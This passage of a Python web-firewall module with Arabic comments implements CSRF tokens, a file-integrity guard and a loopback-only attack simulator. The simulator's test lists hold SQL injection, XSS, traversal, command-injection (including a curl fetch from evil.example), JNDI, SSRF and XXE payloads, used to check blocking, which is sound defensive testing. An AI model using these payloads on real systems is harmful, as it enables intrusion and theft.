    def _forward(self, environ, start_response, ip, incident):
        started = [False]

        def sr(status, headers, exc_info=None):
            started[0] = True
            return start_response(status, self._harden(headers), exc_info)

        try:
            result = self.app(environ, sr)
            def stream():
                try:
                    yield from result
                except Exception as exc:
                    self.audit.write(event="app-error", ip=ip, incident=incident, error=type(exc).__name__)
                    if started[0]:
                        raise  # cannot safely replace an already-started HTTP response
                    yield from self._respond(start_response, 500,
                        {"error": "internal", "incident": incident, "message": "حدث خطأ داخلي"})
                finally:
                    close = getattr(result, "close", None)
                    if close is not None:
                        close()
            return stream()
        except Exception as exc:  # احتواء: لا Traceback للعميل
            self.audit.write(event="app-error", ip=ip, incident=incident, error=type(exc).__name__)
            if started[0]:
                raise
            return self._respond(start_response, 500,
                                 {"error": "internal", "incident": incident,
                                  "message": "حدث خطأ داخلي"})

    # ---- رموز CSRF وتوقيع القيم ----
    def csrf_token(self, session_id: str) -> str:
        ts = str(int(self.cfg.clock()))
        mac = hmac.new(self.cfg.secret, f"csrf|{session_id}|{ts}".encode(), "sha256").hexdigest()
        return f"{ts}.{mac}"

    def check_csrf(self, session_id: str, token: str, max_age: int = 3600) -> bool:
        if not isinstance(token, str) or not re.fullmatch(r"[0-9]{1,16}\.[0-9a-f]{64}", token):
            return False
        try:
            ts, mac = token.split(".")
            age = self.cfg.clock() - int(ts)
        except (ValueError, AttributeError):
            return False
        good = hmac.new(self.cfg.secret, f"csrf|{session_id}|{ts}".encode(), "sha256").hexdigest()
        return 0 <= age <= max_age and hmac.compare_digest(mac, good)


# ─────────────────── الإصلاح الذاتي: حارس السلامة (L10) ───────────────────
class ManifestTampered(Exception):
    pass


@dataclass
class Finding:
    kind: str      # modified | deleted | new
    path: str


class IntegrityGuard:
    """يأخذ لقطة موقّعة بـHMAC لملفات الشيفرة والأصول، ويخزّن نسخًا في خزنة
    مخاطَبة بالمحتوى. عند التغيير: يستعيد المعدّل/المحذوف ويحجر الملف الجديد غير المتوقع.
    راقب مجلدات الشيفرة والأصول الثابتة فقط، لا مجلدات رفع المستخدمين."""

    IGNORE = ("__pycache__", ".pyc", ".log", ".tmp", ".swp")

    def __init__(self, roots: Iterable[str], vault: str, audit: Optional[AuditLog] = None,
                 secret: Optional[bytes] = None, auto_heal: bool = True, auto_quarantine: bool = True):
        self.roots = [Path(r).resolve() for r in roots]
        self.vault = Path(vault).resolve()
        for r in self.roots:
            if self.vault == r or r in self.vault.parents:
                raise ValueError("vault must live outside watched roots")
        (self.vault / "blobs").mkdir(parents=True, exist_ok=True)
        (self.vault / "quarantine").mkdir(parents=True, exist_ok=True)
        self.audit, self.secret = audit, secret or _default_secret()
        self.auto_heal, self.auto_quarantine = auto_heal, auto_quarantine
        self.files: "dict[str, str]" = {}
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    # -- مساعدات --
    def _walk(self, root: Path):
        if root.is_symlink():
            return
        for dp, dn, fn in os.walk(root, followlinks=False):
            for d in list(dn):
                if (Path(dp) / d).is_symlink():
                    yield Path(dp) / d
                    dn.remove(d)
            dn[:] = [d for d in dn if not any(i in d for i in self.IGNORE)]
            for f in fn:
                if any(f.endswith(i) or i in f for i in self.IGNORE):
                    continue
                yield Path(dp) / f

    @staticmethod
    def _sha(data: bytes) -> str:
        return hashlib.sha256(data).hexdigest()

    def _sign(self, files: dict) -> str:
        blob = json.dumps(files, sort_keys=True, ensure_ascii=False).encode()
        return hmac.new(self.secret, blob, "sha256").hexdigest()

    def _save(self) -> None:
        doc = {"files": self.files, "sig": self._sign(self.files)}
        tmp = self.vault / "manifest.json.tmp"
        tmp.write_text(json.dumps(doc, ensure_ascii=False), encoding="utf-8")
        os.replace(tmp, self.vault / "manifest.json")

    def load(self) -> None:
        doc = json.loads((self.vault / "manifest.json").read_text(encoding="utf-8"))
        if not isinstance(doc, dict) or not isinstance(doc.get("sig"), str) or not re.fullmatch(r"[0-9a-f]{64}", doc["sig"]) or not hmac.compare_digest(doc["sig"], self._sign(doc.get("files", {}))):
            raise ManifestTampered("manifest signature mismatch")
        files = doc["files"]
        if not isinstance(files, dict) or any(
            not isinstance(path, str) or not self._safe_path(Path(path)) or
            not isinstance(sha, str) or not re.fullmatch(r"[0-9a-f]{64}", sha)
            for path, sha in files.items()
        ):
            raise ManifestTampered("invalid manifest paths")
        self.files = files

    def _event(self, event: str, **kw) -> None:
        if self.audit:
            self.audit.write(event=event, **kw)

    # -- العمليات --
    def snapshot(self) -> int:
        files = {}
        for root in self.roots:
            for p in self._walk(root):
                if not self._safe_path(p) or p.is_symlink() or not p.is_file():
                    continue
                data = p.read_bytes()
                sha = self._sha(data)
                blob = self.vault / "blobs" / sha
                if blob.is_symlink() or (blob.exists() and (not blob.is_file() or self._sha(blob.read_bytes()) != sha)):
                    raise ManifestTampered("untrusted snapshot blob")
                if not blob.exists():
                    with blob.open("xb") as out:
                        out.write(data)
                files[str(p)] = sha
        self.files = files
        self._save()
        return len(files)

    def _safe_path(self, p: Path) -> bool:
        # Reject parent-directory symlinks, including a substituted root.
        if not p.is_absolute():
            return False
        for root in self.roots:
            if root in p.parents:
                try:
                    return p.parent.resolve().is_relative_to(root) and all(
                        not q.is_symlink() for q in p.parents if q == root or root in q.parents
                    ) and ".." not in p.parts
                except (OSError, RuntimeError):
                    return False
        return False

    def check(self) -> "list[Finding]":
        out = []
        for path, sha in self.files.items():
            p = Path(path)
            if not self._safe_path(p) or not p.is_file() or p.is_symlink():
                out.append(Finding("deleted", path))
            elif self._sha(p.read_bytes()) != sha:
                out.append(Finding("modified", path))
        known = set(self.files)
        for root in self.roots:
            for p in self._walk(root):
                if str(p) not in known:
                    out.append(Finding("new", str(p)))
        return out

    def heal(self, findings: "list[Finding]") -> "list[str]":
        actions = []
        for f in findings:
            p = Path(f.path)
            if not self._safe_path(p):
                actions.append(f"unsafe-path:{f.path}")
                continue
            if f.kind in ("modified", "deleted") and f.path in self.files:
                sha = self.files[f.path]
                blob = self.vault / "blobs" / sha
                if blob.is_symlink() or not blob.is_file() or self._sha(blob.read_bytes()) != sha:
                    actions.append(f"vault-corrupt:{f.path}")
                    continue
                p.parent.mkdir(parents=True, exist_ok=True)
                fd, name = tempfile.mkstemp(prefix=".albo3d-", dir=p.parent)
                tmp = Path(name)
                try:
                    with os.fdopen(fd, "wb") as out:
                        out.write(blob.read_bytes())
                    if p.is_file() and not p.is_symlink():
                        shutil.copymode(p, tmp)
                    os.replace(tmp, p)
                finally:
                    tmp.unlink(missing_ok=True)
                actions.append(f"restored:{f.path}")
            elif f.kind == "new" and self.auto_quarantine and f.path not in self.files:
                dest = self.vault / "quarantine" / f"{int(time.time())}_{secrets.token_hex(3)}_{p.name}"
                shutil.move(str(p), str(dest))
                actions.append(f"quarantined:{f.path}")
        return actions

    def scan_and_heal(self) -> "list[Finding]":
        findings = self.check()
        if findings:
            self._event("integrity-violation",
                        findings=[f"{f.kind}:{f.path}" for f in findings])
            if self.auto_heal:
                self._event("integrity-heal", actions=self.heal(findings))
        return findings

    def start(self, interval: float = 30.0) -> None:
        def loop():
            while not self._stop.wait(interval):
                try:
                    self.scan_and_heal()
                except Exception:
                    pass
        self._thread = threading.Thread(target=loop, daemon=True, name="albo3d-integrity")
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()


# ───────────────── أدوات الاختبار: استدعاء WSGI ومحاكي الهجوم ─────────────────
def call_wsgi(app, method="GET", path="/", query="", headers=None, body=b"",
              ip="198.51.100.7", content_type=None, host="site.test", extra=None):
    env = {"REQUEST_METHOD": method, "PATH_INFO": path, "QUERY_STRING": query, "REMOTE_ADDR": ip,
           "SERVER_NAME": host, "SERVER_PORT": "80", "SERVER_PROTOCOL": "HTTP/1.1",
           "HTTP_HOST": host, "HTTP_USER_AGENT": "Mozilla/5.0 (selftest)",
           "wsgi.input": io.BytesIO(body), "wsgi.errors": io.StringIO(), "wsgi.url_scheme": "http",
           "wsgi.version": (1, 0), "wsgi.multithread": True, "wsgi.multiprocess": False,
           "wsgi.run_once": False}
    if body or method in ("POST", "PUT", "PATCH"):
        env["CONTENT_LENGTH"] = str(len(body))
    if content_type:
        env["CONTENT_TYPE"] = content_type
    for k, v in (headers or {}).items():
        env["HTTP_" + k.upper().replace("-", "_")] = v
    env.update(extra or {})
    captured = {}

    def sr(status, hdrs, exc_info=None):
        captured["status"] = int(status.split()[0])
        captured["headers"] = {k.lower(): v for k, v in hdrs}

    data = b"".join(app(env, sr))
    return captured["status"], captured["headers"], data


def demo_app(environ, start_response):
    body = "أهلًا من التطبيق المحمي".encode("utf-8")
    start_response("200 OK", [("Content-Type", "text/plain; charset=utf-8"),
                              ("Content-Length", str(len(body))), ("Server", "leaky/1.0")])
    return [body]


# (الحمولة، التوقع)  block = رفض/حظر، flag = تُسجَّل كإشارة ضعيفة دون رفض
ATTACKS = {
    "sqli": [("' OR '1'='1", "block"), ("1 UNION SELECT username,password FROM users--", "block"),
             ("1; DROP TABLE users", "block"), ("1' AND SLEEP(5)#", "block"),
             ("UNION/**/SELECT 1,2", "block"), ("/*!50000UNION*/ SELECT 1", "block"),
             ("%27%20OR%201%3D1--", "block"), ("%2527%2520OR%25201%253D1--", "block"),
             ("admin' OR 1=1 --", "block"), ("SELECT name FROM users", "flag")],
    "xss": [("<script>alert(1)</script>", "block"), ("<img src=x onerror=alert(1)>", "block"),
            ("<svg onload=alert(1)>", "block"), ("javascript:alert(document.cookie)", "block"),
            ("%3Cscript%3Ealert(1)%3C/script%3E", "block"), ("<iframe src=//evil.example>", "block"),
            ("＜script＞alert(1)＜/script＞", "block")],
    "traversal": [("../../etc/passwd", "block"), ("..%2f..%2f..%2fetc%2fpasswd", "block"),
                  ("....//....//etc/passwd", "block"), ("..%252f..%252fwin.ini", "block")],
    "cmdi": [("; cat /etc/passwd", "block"), ("| whoami", "block"), ("`whoami`", "block"),
             ("$(uname -a)", "block"), ("x && curl http://evil.example/s.sh", "block")],
    "ssrf": [("http://169.254.169.254/latest/meta-data/", "block"), ("http://localhost:22/", "flag"),
             ("gopher://127.0.0.1:6379/_", "flag")],
    "ssti-jndi": [("${jndi:ldap://evil.example/a}", "block"),
                  ("{{ ''.__class__.__mro__ }}", "block"), ("{{7*7}}", "flag")],
}

LEGIT = [
    "مرحبا، كيف حالك؟ أريد حجز موعد", "آل برهم - العائلة", "Please select an item from the list",
    "O'Reilly & Sons", "D'Angelo's café", "price is $5 or $10", "yes; id like to ask a question",
    "5 > 3 and 2 < 4", "I love <3 pizza", "http://localhost:3000 is my dev server",
    "SELECT is a keyword in SQL", "Use the --verbose flag", "email: user@example.com",
    "Call me at 555-1234 # important", "the 'best' one -- by far", "it's 100% fine -- really",
    "5 < 3 and onboarding = fun", "<p>Hello <b>world</b></p>", "C:/Users/Sara/Documents/report.docx",
]


class RedTeam:
    """يهاجم موقعك أنت: in-process على Albo3d، أو على خادم loopback عبر attack_url.
    كل هجمة بعنوان IP جديد وحارس جديد حتى لا تتأثر النتائج ببعضها."""

    def __init__(self, make_guard: Callable[[], Albo3d]):
        self.make_guard = make_guard
        self._n = 0

    def _ip(self) -> str:
        self._n += 1
        return f"203.0.{(self._n // 250) % 250}.{self._n % 250 + 1}"

    def _vectors(self, payload: str):
        yield "query", dict(path="/search", query=urlencode({"q": payload}))
        yield "form", dict(method="POST", path="/search", body=urlencode({"q": payload}).encode(),
                           content_type="application/x-www-form-urlencoded")
        yield "json", dict(method="POST", path="/api", body=json.dumps({"q": payload}).encode(),
                           content_type="application/json")

    def _structural(self):
        """هجمات بنيوية: (الاسم، دالة تنفّذ على حارس جديد وتعيد True عند النجاح في الصد)"""
        def hp(g, ip):
            r1 = call_wsgi(g, path="/.env", ip=ip)[0]
            r2 = call_wsgi(g, path="/", ip=ip)[0]
            return r1 == 403 and r2 == 403

        def scanner(g, ip):
            return call_wsgi(g, headers={"User-Agent": "sqlmap/1.7"}, ip=ip)[0] == 403

        def smuggle(g, ip):
            # الوزن 80 يتجاوز عتبة الحظر: رفض + حظر مباشر
            return call_wsgi(g, method="POST", body=b"abc", ip=ip,
                             extra={"HTTP_TRANSFER_ENCODING": "chunked"})[0] == 403

        def method(g, ip):
            return call_wsgi(g, method="TRACE", ip=ip)[0] == 405

        def oversize(g, ip):
            return call_wsgi(g, method="POST", body=b"a" * (g.cfg.max_body + 1), ip=ip)[0] == 413

        def csrf(g, ip):
            return call_wsgi(g, method="POST", body=b"a=1", ip=ip,
                             content_type="application/x-www-form-urlencoded",
                             headers={"Origin": "https://evil.example"})[0] == 403

        def nosql(g, ip):
            return call_wsgi(g, method="POST", body=b'{"user":{"$ne":null}}', ip=ip,
                             content_type="application/json")[0] == 403

        def proto(g, ip):
            return call_wsgi(g, method="POST", body=b'{"__proto__":{"admin":true}}', ip=ip,
                             content_type="application/json")[0] == 403

        def xxe(g, ip):
            xml = (b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                   b'<foo>&xxe;</foo>')
            return call_wsgi(g, method="POST", body=xml, ip=ip, content_type="application/xml")[0] == 403

        def upload(g, ip):
            b = (b'--B\r\nContent-Disposition: form-data; name="f"; filename="shell.php"\r\n'
                 b'Content-Type: image/png\r\n\r\nGIF89a\r\n--B--\r\n')
            return call_wsgi(g, method="POST", body=b, ip=ip,
                             content_type="multipart/form-data; boundary=B")[0] == 403

        def flood(g, ip):
            codes = [call_wsgi(g, ip=ip)[0] for _ in range(200)]
            return 429 in codes and codes[-1] == 403

        def crlf(g, ip):
            return call_wsgi(g, path="/x%0d%0aSet-Cookie:%20a=b", ip=ip)[0] == 403

        return [("honeypot+ban", hp), ("scanner-ua", scanner), ("request-smuggling", smuggle),
                ("method-trace", method), ("oversize-body", oversize), ("csrf-origin", csrf),
                ("nosql-injection", nosql), ("prototype-pollution", proto), ("xxe", xxe),
                ("php-upload", upload), ("flood→ban", flood), ("crlf-injection", crlf)]

    def run(self) -> dict:
        rep = {"categories": {}, "false_positives": [], "structural": {}, "legit_total": 0}
        for cat, items in ATTACKS.items():
            tot = ok = 0
            misses = []
            for payload, expect in items:
                for vec, kw in self._vectors(payload):
                    g, ip = self.make_guard(), self._ip()
                    status = call_wsgi(g, ip=ip, **kw)[0]
                    flagged = g.rep.score(ip) > 0
                    good = (status in (403, 429)) if expect == "block" else (flagged and status == 200)
                    tot += 1
                    ok += good
                    if not good:
                        misses.append((payload, vec, status))
            rep["categories"][cat] = {"total": tot, "ok": ok, "misses": misses}
        for text in LEGIT:
            for vec, kw in self._vectors(text):
                g, ip = self.make_guard(), self._ip()
                rep["legit_total"] += 1
                status = call_wsgi(g, ip=ip, **kw)[0]
                if status != 200:
                    rep["false_positives"].append((text, vec, status))
        for name, fn in self._structural():
            try:
                rep["structural"][name] = bool(fn(self.make_guard(), self._ip()))
            except Exception as e:  # noqa
                rep["structural"][name] = False
        return rep

    @staticmethod
    def format(rep: dict) -> str:
        lines = ["═══ تقرير البعد القاطع – الاعتدال ═══"]
        for cat, r in rep["categories"].items():
            lines.append(f"  {cat:<10} {r['ok']}/{r['total']}")
            for m in r["misses"]:
                lines.append(f"      ✗ {m}")
        lines.append("  — هجمات بنيوية —")
        for k, v in rep["structural"].items():
            lines.append(f"  {'✓' if v else '✗'} {k}")
        fp = rep["false_positives"]
        lines.append(f"  إيجابيات كاذبة: {len(fp)}/{rep['legit_total']}")
        for f in fp:
            lines.append(f"      ✗ {f}")
        return "\n".join(lines)

    @staticmethod
    def passed(rep: dict) -> bool:
        return (all(r["ok"] == r["total"] for r in rep["categories"].values())
                and all(rep["structural"].values()) and not rep["false_positives"])


def attack_url(base: str) -> int:
    """يختبر خادمًا محليًا فقط (loopback). يرفض أي هدف آخر عمدًا."""
    import urllib.request
    import urllib.error
    try:
        parsed = urlsplit(base)
        host = parsed.hostname or ""
        is_loop = (parsed.scheme in ("http", "https") and
                   not parsed.username and not parsed.password and
                   not parsed.query and not parsed.fragment and
                   (host == "localhost" or ipaddress.ip_address(host).is_loopback))
    except ValueError:
        is_loop = False
    if not is_loop:
        print("مرفوض: المحاكي يعمل على localhost/127.0.0.1 فقط. اختبر نسختك المحلية أو بيئة staging خاصة بك عبر selftest.")
        return 2
    # Do not use proxy settings or follow redirects to external hosts.
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *args, **kwargs):
            return None
    if host == "localhost":
        # Resolve localhost deterministically rather than using external DNS.
        base = parsed._replace(netloc="127.0.0.1" + (f":{parsed.port}" if parsed.port else "")).geturl()
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect())
    bad = 0
    for cat, items in ATTACKS.items():
        for payload, expect in items:
            if expect != "block":
                continue
            url = base.rstrip("/") + "/search?" + urlencode({"q": payload})
            try:
                with opener.open(url, timeout=5) as response:
                    code = response.status
            except urllib.error.HTTPError as e:
                code = e.code
            ok = code in (403, 429)
            bad += (not ok)
            print(f"{'✓' if ok else '✗'} [{cat}] {payload[:50]!r} → {code}")
    return 1 if bad else 0


def _make_test_guard() -> Albo3d:
    return Albo3d(demo_app, Config(log_path=os.devnull))


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(prog="albo3d", description="البعد القاطع – الاعتدال")
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("selftest", help="يشغّل محاكي الهجوم على نسخة in-process")
    a = sub.add_parser("attack", help="يختبر خادم loopback محلي"); a.add_argument("url")
    v = sub.add_parser("verify-log", help="يتحقق من سلامة سجل التدقيق"); v.add_argument("path")
    s = sub.add_parser("serve", help="خادم تجريبي محمي على 127.0.0.1")
    s.add_argument("--port", type=int, default=8080)
    args = ap.parse_args(argv)
    if args.cmd == "selftest":
        rep = RedTeam(_make_test_guard).run()
        print(RedTeam.format(rep))
        return 0 if RedTeam.passed(rep) else 1
    if args.cmd == "attack":
        return attack_url(args.url)
    if args.cmd == "verify-log":
        ok, line = AuditLog.verify(args.path)
        print("السجل سليم ✓" if ok else f"تلاعب أو تلف عند السطر {line} ✗")
        return 0 if ok else 1
    if args.cmd == "serve":
        from wsgiref.simple_server import make_server
        app = Albo3d(demo_app, Config())
        print(f"http://127.0.0.1:{args.port}  (Ctrl+C للإيقاف)")
        make_server("127.0.0.1", args.port, app).serve_forever()
    return 0


if __name__ == "__main__":
    sys.exit(main())
